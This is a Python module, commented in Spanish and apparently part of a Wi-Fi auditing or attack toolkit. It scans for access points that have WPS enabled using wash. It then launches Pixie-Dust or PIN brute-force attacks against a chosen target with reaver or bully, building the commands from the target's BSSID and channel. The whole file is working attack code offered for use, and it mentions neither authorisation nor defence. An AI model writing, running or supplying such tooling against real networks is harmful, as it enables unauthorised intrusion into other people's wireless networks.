#!/usr/bin/env python3
"""WPS: reconocimiento (wash) y ataques activos (reaver / bully)."""

from utilitis.activeDisable import loadMonitorIface
from utilitis.terminal import launchInTerminal
from utilitis.common import (
    RED, GREEN, YELLOW, GRAY, RESET,
    requireTools, toolInstalled, setChannel,
)
from config.logEvent import logEvent


def scanWPS():
    """Lanza wash para listar los APs con WPS activo en una ventana externa."""
    if not requireTools("wash"):
        return
    iface = loadMonitorIface()
    if not iface:
        print(f"{RED}[!] No hay interfaz en modo monitor.{RESET}")
        return

    print(f"\n{YELLOW}[*] Escaneando redes con WPS activo...{RESET}")
    print(f"{GRAY}    Se abrira una ventana con wash. Cierrala para terminar.{RESET}")

    proc = launchInTerminal(
        "Escaneo WPS (wash)",
        f"wash -i {iface}",
        keepOpen=True,
    )
    if not proc:
        return
    logEvent("Escaneo WPS con wash")
    input("\nENTER para volver al menu...")


def attackWPS(target):
    """Ataque WPS activo contra el objetivo: Pixie-Dust o bruteforce."""
    if not target:
        print(f"{RED}[!] No hay red seleccionada.{RESET}")
        return
    iface = loadMonitorIface()
    if not iface:
        print(f"{RED}[!] No hay interfaz en modo monitor.{RESET}")
        return

    bssid = target["bssid"]
    ch = target["ch"]
    setChannel(iface, ch)

    print(f"\n{GRAY}Objetivo WPS: {target['essid']} ({bssid}) canal {ch}{RESET}")
    print("1. Pixie-Dust (reaver -K)  [rapido]")
    print("2. Bruteforce de PIN (reaver)  [lento]")
    if toolInstalled("bully"):
        print("3. Pixie-Dust con bully")
    print("0. Cancelar")

    sel = input("Elige el ataque: ").strip()

    if sel == "1":
        if not requireTools("reaver"):
            return
        cmd = f"reaver -i {iface} -b {bssid} -c {ch} -K 1 -vv"
        title = "WPS Pixie-Dust (reaver)"
    elif sel == "2":
        if not requireTools("reaver"):
            return
        cmd = f"reaver -i {iface} -b {bssid} -c {ch} -vv"
        title = "WPS Bruteforce (reaver)"
    elif sel == "3" and toolInstalled("bully"):
        cmd = f"bully -b {bssid} -c {ch} -d -v 3 {iface}"
        title = "WPS Pixie-Dust (bully)"
    else:
        return

    print(f"{YELLOW}[*] Lanzando {title}. Puede tardar; observa la ventana.{RESET}")
    proc = launchInTerminal(title, cmd, keepOpen=True)
    if not proc:
        return
    logEvent(f"Ataque WPS ({title}) contra {bssid}")
    input("\nENTER para volver al menu (el ataque sigue en su ventana)...")
